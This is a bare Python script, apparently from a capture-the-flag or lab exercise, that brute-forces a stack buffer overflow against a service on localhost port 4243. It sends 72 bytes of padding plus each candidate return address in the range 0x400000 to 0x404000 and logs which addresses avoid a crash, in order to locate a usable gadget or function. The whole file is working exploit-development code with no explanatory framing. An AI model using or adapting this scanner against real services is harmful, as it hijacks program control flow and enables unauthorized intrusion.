import socket, struct, sys
def classify(ret):
    s=socket.socket(); s.settimeout(0.2)
    try: s.connect(("127.0.0.1",4243))
    except: return "noconn"
    try: s.recv(4096)
    except: pass
    try: s.sendall(b"A"*72+struct.pack("<Q",ret))
    except: s.close(); return "senderr"
    out=b""
    try:
        while True:
            d=s.recv(4096)
            if not d: break
            out+=d
    except socket.timeout: out+=b"<T>"
    except: pass
    s.close()
    if b"unauthorized" in out: return "SURVIVE"
    if b"<T>" in out: return "HANG"
    return "crash"
hits=[]
for ret in range(0x400000,0x404000):
    c=classify(ret)
    if c in ("SURVIVE","HANG"):
        hits.append((ret,c)); print(hex(ret),c); sys.stdout.flush()
    if ret%0x400==0: print("...at",hex(ret),"hits",len(hits)); sys.stdout.flush()
print("DONE hits:",[(hex(a),b) for a,b in hits]); sys.stdout.flush()
